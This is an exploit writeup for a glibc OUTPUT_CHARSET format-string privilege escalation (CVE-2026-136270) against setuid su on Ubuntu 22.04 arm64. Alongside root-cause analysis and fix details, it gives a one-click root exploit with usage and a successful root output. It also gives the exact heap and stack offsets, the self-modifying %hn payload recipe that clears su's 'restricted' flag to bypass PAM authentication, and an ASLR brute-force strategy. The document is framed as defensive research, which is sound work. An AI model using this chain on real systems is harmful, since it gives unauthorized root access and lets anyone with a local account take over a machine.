# CVE-2026-136270 ("glibchit"): glibc `OUTPUT_CHARSET` Format-String LPE on Ubuntu 22.04 arm64

This writeup covers a local privilege-escalation chain for
**CVE-2026-136270** / **GLIBC-SA-2026-0033** ("glibchit"). An attacker-controlled
`OUTPUT_CHARSET` environment variable reaches glibc's gettext conversion path
inside a setuid program, produces an unterminated converted message, and passes
it to `warnx()` as a format string. The target is util-linux `su` on Ubuntu
22.04 LTS, aarch64.

> **Use only on systems you own or have explicit permission to test.** This
> research is published for defensive validation and security education.

## Prerequisites

The exploit is calibrated to one setuid `su` build. On a different binary or
patched glibc, the preflight layout probe fails before any memory write is
attempted.

- **OS / architecture:** Ubuntu 22.04 LTS, aarch64.
- **Vulnerable glibc:** `2.35-0ubuntu3.15`. Ubuntu fixed the issue in
  `2.35-0ubuntu3.19` and later; `2.35-0ubuntu3.20` was available as an update
  during testing.
- **Target:** setuid-root `/usr/bin/su` from util-linux `2.37.2-4ubuntu3.6`
  with SHA-256:
  `ff137a28462dcb543ba5ab1c11bad8dc573eee58eca65fd56412e988c22ddd89`.
- **German translation catalog:** required for the warning message used by the
  chain. On Ubuntu 22.04 install `language-pack-de`, which pulls
  `language-pack-de-base` and provides
  `/usr/share/locale-langpack/de/LC_MESSAGES/util-linux.mo`.
- **PAM service:** `/etc/pam.d/runuser-l` must exist (stock Ubuntu 22.04
  supplies it).
- **Local access:** an unprivileged user account. `oneclick.py` refuses euid 0
  so the proof starts from an unprivileged process.
- **Python:** Python 3.10+ with the standard library only. Python 3.10.12
  (Ubuntu 22.04's system Python) was used for testing.

Install the catalog on the test system:

```sh
sudo apt-get update
sudo apt-get install -y language-pack-de
```

Verify the target components:

```sh
ls -l /usr/bin/su                  # must be setuid root (mode 4755)
sha256sum /usr/bin/su
dpkg-query -W -f='${Package} ${Version}\n' libc6 util-linux language-pack-de
```

## 1-Click Exploit

`oneclick.py` is a self-contained, no-argument proof of the vulnerability.
Run it from the repository root as an unprivileged user:

```sh
python3 ./oneclick.py
```

The script runs the preflight checks, probes the `OUTPUT_CHARSET` leak and stack
offsets, brute-forces the randomized stack bits, and executes a command as
root. The default root command is:

```sh
id; test -r /etc/shadow && echo SHADOW_READABLE
```

The command output is displayed in a `ROOT PROOF` banner. A successful run on
the calibrated Ubuntu 22.04.5 aarch64 test system (4 vCPU) produced:

```text
==================================================================
 CVE-2026-136270 / GLIBC-SA-2026-0033 (glibchit) one-click root proof
==================================================================
[*] Target: /usr/bin/su (sha256 ff137a28462dcb54...)
[*] Checking the OUTPUT_CHARSET leak and stack layout...
[+] Preflight OK: leak confirmed at expected stack offsets (0xd0, 0x100, 0x420).
[*] Running as an unprivileged user; waiting for root (workers=96, max_attempts=40000, timeout=0.20s)...
[*] Command to run as root: id; test -r /etc/shadow && echo SHADOW_READABLE

==================================================================
 ROOT PROOF: command executed as uid 0
==================================================================
uid=0(root) gid=0(root) groups=0(root)
SHADOW_READABLE
==================================================================
[+] Root obtained after 1985 attempts in 7.18s (winning SP low16=0x2870, marker latency=29.7 ms)
```

Pass a custom root command with `-c`:

```sh
python3 ./oneclick.py -c 'id; whoami'
```

Optional flags:

| Flag | Default | Description |
|---|---|---|
| `-c`, `--command` | `id; test -r /etc/shadow && echo SHADOW_READABLE` | Command executed as root |
| `--workers` | `0` (auto) | Maximum concurrent `su` executions; auto selects up to 96 based on CPU count |
| `--attempts` | `40000` | Maximum total executions before giving up |
| `--timeout` | `0.2` | Per-attempt timeout in seconds |

Exit status is `0` when the root marker is observed, `1` if the attempt budget
is exhausted, `2` for prerequisite or preflight failures or invocation as root,
and `130` if interrupted. On success or interrupt, the runner kills and reaps
competing child processes.

## Validation Summary

### Tested Environment

| Component | Value |
|---|---|
| OS | Ubuntu 22.04.5 LTS, aarch64 (4 vCPU VM) |
| Kernel | `5.15.0-191-generic` |
| glibc | `2.35-0ubuntu3.15` (vulnerable; update candidate `2.35-0ubuntu3.20`) |
| util-linux | `2.37.2-4ubuntu3.6` |
| `/usr/bin/su` SHA-256 | `ff137a28462dcb543ba5ab1c11bad8dc573eee58eca65fd56412e988c22ddd89` |
| Catalog | `language-pack-de-base` (`/usr/share/locale-langpack/de/LC_MESSAGES/util-linux.mo`) |
| Runtime | Python 3.10.12, standard library only |

### Recorded Runs

All runs below were performed as an unprivileged local user on the tested
target. The wrapper prints its marker only after `/usr/bin/id -u` returns `0`.

| Script | Command | Attempts | Elapsed | Winning SP low16 | Marker latency |
|---|---|---:|---:|---|---:|
| `oneclick.py` | default proof command | 1985 | 7.18 s | `0x2870` | 29.7 ms |
| `oneclick.py` | `id; test -r /etc/shadow && echo ROOT_ONLY_FILE_OK` | 3018 | 10.92 s | `0x39b0` | 53.7 ms |
| `oneclick.py` (final validation) | default proof command | 6475 | 21.94 s | `0xc5b0` | 46.5 ms |
| `exploit.py` | `id` | 3896 | 13.58 s | `0x0fa0` | 34.3 ms |
| `exploit.py` | `id; test -r /etc/shadow && echo SHADOW_READABLE` | 4546 | 16.17 s | `0xf8c0` | 41.0 ms |
| `exploit.py` | `id` | 2678 | 9.48 s | `0xe750` | 36.1 ms |

The default proof runs printed `uid=0(root) gid=0(root) groups=0(root)` and
`SHADOW_READABLE`. The custom one-click run printed `ROOT_ONLY_FILE_OK`.
Throughput was about 280 to 300 `su` executions per second. The failure path
(`--attempts 200 --workers 32 --timeout 0.05`) exited with status `1` and left
no `su` children or zombies.

Running `oneclick.py` with `sudo` exits with status `2` before the probe or
brute force stage, since starting as root would not prove privilege escalation.

## Root Cause

- **Advisory:** GLIBC-SA-2026-0033
- **CVE:** CVE-2026-136270 ("glibchit")
- **Weakness:** CWE-134, use of externally-controlled format string
- **Upstream fix:** glibc commit
  `360590d3b2339f1418e82806c334a3dffc7313e7` (glibc 2.45, backported to stable
  branches)

glibc's `get_output_charset()` in `intl/dcigettext.c` reads `OUTPUT_CHARSET`
with `getenv()` even when the process is marked `AT_SECURE` (as setuid and
setgid programs are). `OUTPUT_CHARSET` was missing from `UNSECURE_ENVVARS`, so
the variable survived the dynamic loader's sanitization in the setuid process.

Re-encoding a translated message into a non-ASCII-compatible charset can
therefore inject bytes into messages chosen by the program. The upstream fix
adds `OUTPUT_CHARSET` to `UNSECURE_ENVVARS` and switches the lookup to
`__libc_secure_getenv()`, so an `AT_SECURE` process never reads an
attacker-supplied value.

### The UTF-7 Unterminated-Output Path

The chain uses conversion from UTF-8 to **UTF-7**:

1. `su` calls `warnx(_("ignoring --preserve-environment, it's mutually
   exclusive with --login"))`. With `LANGUAGE=de`, gettext loads the German
   message and converts it to the charset selected by `OUTPUT_CHARSET`.
2. The gettext conversion length includes the terminating NUL. glibc's UTF-7
   converter encodes the NUL as `+AA` and leaves pending bits in its conversion
   state. The final stateful flush that would complete `+AAA-` is not performed
   by this gettext conversion path.
3. The converted message has no NUL terminator. gettext returns a
   length-delimited buffer to `su`, which passes it to `warnx()` as a C string.
   `vfprintf()` reads past the 76-byte converted prefix into stale heap data.

The German message is 73 bytes:

```text
--preserve-environment wird ignoriert, wird durch --login ausgeschlossen.
```

After UTF-7 conversion, the message plus the NUL encoding `+AA` occupies
**76 bytes**.

### Heap Reuse and Payload Placement

The attacker controls the full 9007-byte `OUTPUT_CHARSET` value. glibc's
charset handling allocates a 9008-byte copy (`strlen + 1`), parses and
truncates it for the gconv specification, and frees it. An `ltrace` of the
target during the warning call shows the relevant allocation sequence (base
addresses trimmed):

```text
malloc(9008) = ...93500          # copy of OUTPUT_CHARSET
malloc(9010) = ...95860          # normalized charset storage
free(...9334e0)                  # small parser copy
free(...93500)                   # full 9008-byte attacker copy
malloc(208)  = ...93500          # +0x0000
malloc(90)   = ...935e0          # +0x00e0
malloc(112)  = ...94600          # +0x1100
malloc(4080) = ...94680          # +0x1180 = +4480
```

The 4080-byte request is gettext's `INITIAL_BLOCK_SIZE` conversion block in
`intl/dcigettext.c`. Its layout in glibc 2.35 is:

```c
typedef struct transmem_list {
    struct transmem_list *next;   /* +0x00 */
    char data[];                  /* +0x08: freemem */
} transmem_block_t;

outbuf = freemem + sizeof(size_t); /* +0x10: converted string starts here */
```

The conversion block is allocated at offset `0x1180` (`4480`) inside the freed
`OUTPUT_CHARSET` copy, and converted output begins 16 bytes later at offset
`4496`. After the 76-byte converted warning, `vfprintf()` reads stale bytes
starting at:

```text
4480 + 16 + 76 = 4572
```

The `OUTPUT_CHARSET` value is laid out as:

```text
[0 .. 6]       "UTF-7//"
[7 .. 4571]    'A' filler
[4572 .. ]     format string
[ ... 9006]    'A' padding (total 9007 bytes)
```

`gconv_parse_code()` treats `//` after `UTF-7` as suffix separators and
truncates the parsed copy to `UTF-7`. The format-string payload avoids `/`,
`,`, and NUL so it cannot alter that parsing. The 9007-byte total length keeps
the allocation size and subsequent heap carving deterministic for this build.
Other builds require independent calibration.

### Stack Layout at `warnx()`

At the `warnx@plt` call site in `su_main` (`su_main + 0x6080`), AArch64
variadic arguments map into the caller's frame and overflow area. For argument
indices `N >= 8`, slot `N` is at `SP + 8 * (N - 8)`:

| Argument | Value at `warnx` | Role |
|---|---|---|
| 26 | `SP + 0xd0` | points to the arg34 slot (layout probe fingerprint) |
| 34 | `SP + 0x100` | points to the arg40 slot |
| 40 | `SP + 0x420` | initial stack pointer value; retargeted by first `%hn` |
| slot 122 | `SP + 0x390` | packed `struct su_context` bitfield word |

In util-linux 2.37.2, the bitfield word is laid out as:

```c
unsigned int runuser :1,                 /* bit 0  */
             runuser_uopt :1,            /* bit 1  */
             isterm :1,                  /* bit 2  */
             fast_startup :1,            /* bit 3  */
             simulate_login :1,          /* bit 4  */
             change_environment :1,      /* bit 5  */
             ...
             restricted :1;              /* bit 11 */
```

At entry to the warning, the 16-bit word is `0x0810` (`restricted=1`,
`simulate_login=1`). The exploit overwrites it with `0x0011` (`runuser=1`,
`simulate_login=1`, `restricted=0`). Immediately after `warnx` returns,
`su_main` executes:

```asm
6084: ldrh w0, [sp, #912]     // bitfield word
6088: orr  w0, w0, #0x20      // set change_environment (bit 5)
608c: strh w0, [sp, #912]
```

This leaves the word as `0x0031`.

### Bypassing PAM Authentication

With `runuser=1`, `simulate_login=1`, and `restricted=0`,
`supam_authenticate()` selects the `runuser-l` PAM service and takes the
runuser short-circuit:

```c
if (su->runuser) {
    /*
     * This is the only difference between runuser(1) and su(1). The command
     * runuser(1) does not required authentication, because user is root.
     */
    if (su->restricted)
        errx(EXIT_FAILURE, _("may not be used by non-root users"));
    return;
}

rc = pam_authenticate(su->pamh, 0);
```

Because `restricted` was cleared, the function returns before
`pam_authenticate()` and `pam_acct_mgmt()`. `pam_start("runuser-l", ...)`
succeeds on stock Ubuntu because `/etc/pam.d/runuser-l` is present, and `su`
proceeds to execute the requested command as uid 0.

### Self-Modifying Format String

The format string is deliberately non-positional. Positional `%N$` formats
cause `vfprintf()` to pre-scan arguments before processing directives, which
prevents a write from affecting an argument used later in the same format.
With a sequential format string, arguments are consumed from the `va_list`
one at a time. A write through an earlier argument can modify a future
argument's stack slot before `vfprintf()` reads it.

Let `SP` be the low 16 bits of the guessed `su_main` stack pointer. The initial
printed count is `C0 = 76`, from the converted warning prefix:

```text
payload = "%c"*32 + "%W1c%hn" + "%c"*4 + "%W2c%hn"

after 32 x %c:             count = 76 + 32 = 108
arg34 -> &arg40_slot:
    W1 = ((SP + 0x390) - 108) mod 65536
    %W1c prints W1 bytes (arg33); %hn writes low16 of count through arg34
    => arg40 slot now holds SP + 0x390 (for valid guesses)
then 4 x %c (args 35..38) and %W2c (arg39):
    W2 = (0x11 - ((SP + 0x390) + 4)) mod 65536
    %hn through modified arg40 (slot 122) writes 0x0011 to the bitfield
```

If `W1` or `W2` is zero, the script substitutes `65536` so the corresponding
argument is still consumed and the modulo-65536 count is unchanged. Generated
payloads contain only `%`, `c`, digits, `h`, and `n` (about 90 bytes), padded
with `A` to fill the 4435-byte tail.

The first write changes only the low 16 bits of arg40 via `%hn`. If
`SP + 0x420` and `SP + 0x390` lie in different 64 KiB regions, the untouched
high 48 bits point one page too high and the second write misses the bitfield.
This occurs for 9 of the 4096 possible 16-byte-aligned `SP` low16 values
(`0xfbe0` through `0xfc60`); those guesses are excluded from `VALID_GUESSES`.

### 12-Bit Stack ASLR Brute Force

- The stack pointer is 16-byte aligned, so 12 bits (bits 4..15) vary: 4096
  possible low16 values per `su` execution.
- `VALID_GUESSES` contains 4087 usable values. Since every execution randomizes
  `SP` independently, the effective success probability is:

  ```text
  (4087 / 4096) * (1 / 4096) ~= 1 / 4105 per execution
  ```

- `exploit.py` and `oneclick.py` use a single-threaded `selectors` event loop
  rather than Python threads. Up to 96 `su` attempts are kept in flight with a
  0.2 s per-attempt timeout, yielding about 280 to 300 attempts per second on
  the 4-vCPU test VM. Expected runtime is roughly 15 seconds; the default
  40,000-attempt cap leaves a failure probability of about `5.9e-5`.
- Failed attempts are killed at the per-attempt timeout and reaped so unfinished
  processes do not accumulate.
- A successful attempt is detected by a marker printed by the command wrapper:

  ```sh
  printf '__ROOT_UID__:%s\n' "$(/usr/bin/id -u)"; <command>
  ```

  The marker `__ROOT_UID__:0\n` is emitted only when `/usr/bin/id -u` returns
  `0`. Once it appears, all other in-flight attempts are killed and the winning
  attempt's output is drained and displayed.

## Full Exploit Usage

`exploit.py` provides the full PoC with options for validation and
experimentation:

```sh
python3 ./exploit.py --probe-only
python3 ./exploit.py
python3 ./exploit.py -c 'id; test -r /etc/shadow && echo SHADOW_READABLE'
python3 ./exploit.py --workers 96 --attempts 40000 --timeout 0.2
```

Options:

| Option | Default | Description |
|---|---|---|
| `-c`, `--command` | `id` | Command executed as root through `su -l -p -c` |
| `--target` | `/usr/bin/su` | Setuid target binary path |
| `--probe-only` | off | Only verify the leak and layout; do not run the write stage |
| `--workers` | `96` | Maximum concurrent `su` executions |
| `--attempts` | `40000` | Maximum total executions before giving up |
| `--timeout` | `0.2` | Per-attempt timeout in seconds |
| `--post-timeout` | `1.0` | Output collection window after the root marker appears |

`--probe-only` runs a read-only positional leak probe,
`PROBE:%26$p:%34$p:%40$p:END`, and checks the three stack offsets against the
calibrated values. It performs no writes. On a patched build, the malicious
`OUTPUT_CHARSET` is ignored in `AT_SECURE` mode and the probe fails.

Exit codes: `0` for success (or a passing probe-only run), `1` when the attempt
budget is exhausted, `2` for preflight or layout failure, and `130` when
interrupted.

## Scope and Limitations

- **Single calibrated target.** The offsets above are specific to Ubuntu
  22.04 arm64, glibc `2.35-0ubuntu3.15`, util-linux `su` `2.37.2-4ubuntu3.6`,
  and the German catalog from `language-pack-de`. Other distributions, Ubuntu
  releases, architectures, or `su` builds require independent calibration.
- **Probabilistic runtime.** Twelve bits of stack ASLR are brute-forced by
  repeatedly executing `su`. The default 40,000-attempt cap leaves a failure
  probability of about `5.9e-5`.
- **Catalog dependency.** The chain relies on the specific German warning
  message to produce the 76-byte unterminated UTF-7 prefix and a matching heap
  layout. Removing `language-pack-de` breaks the exploit.
- **Patched systems are not affected.** With the fix applied, `OUTPUT_CHARSET`
  is ignored in `AT_SECURE` processes and the preflight probe fails before any
  write is attempted.

## Fix and Cleanup

- **Upstream fix:** commit `360590d3b2339f1418e82806c334a3dffc7313e7`, adding
  `OUTPUT_CHARSET` to `UNSECURE_ENVVARS` and reading it with
  `__libc_secure_getenv()`.
- **Ubuntu 22.04:** update to `libc6` `2.35-0ubuntu3.19` or newer
  (`2.35-0ubuntu3.20` was the available update during testing).
- On a patched build, `OUTPUT_CHARSET` is ignored in `AT_SECURE` processes, so
  the leak probe fails and the brute-force stage is never attempted.

If a test system was pinned to the vulnerable `libc6` package, restore it with:

```sh
sudo apt-mark unhold libc6 libc6-dbg libc-bin
sudo apt-get update
sudo apt-get install --only-upgrade libc6 libc6-dbg libc-bin
```

Optional cleanup of packages installed for research and testing:

```sh
sudo apt-get remove language-pack-de gdb ltrace util-linux-locales
sudo apt-get autoremove
```

Keep the German language pack installed while reproducing the PoC; the probe
fails without the `util-linux.mo` catalog.

## References

- glibchit: CVE-2026-136270 / GLIBC-SA-2026-0033, <https://glibchit.com/>
- Upstream glibc fix, commit `360590d3b2339f1418e82806c334a3dffc7313e7`:
  <https://sourceware.org/git/?p=glibc.git;a=commit;h=360590d3b2339f1418e82806c334a3dffc7313e7>
- CVE record: <https://www.cve.org/CVERecord?id=CVE-2026-136270>
- Relevant glibc 2.35 sources: `intl/dcigettext.c`, `intl/loadmsgcat.c`,
  `iconvdata/utf-7.c`, `iconv/gconv_charset.c`, and
  `sysdeps/generic/unsecvars.h`.
- util-linux source: `login-utils/su-common.c` (the `su_context` bitfields,
  `supam_authenticate()`, and the `--preserve-environment` warning path).
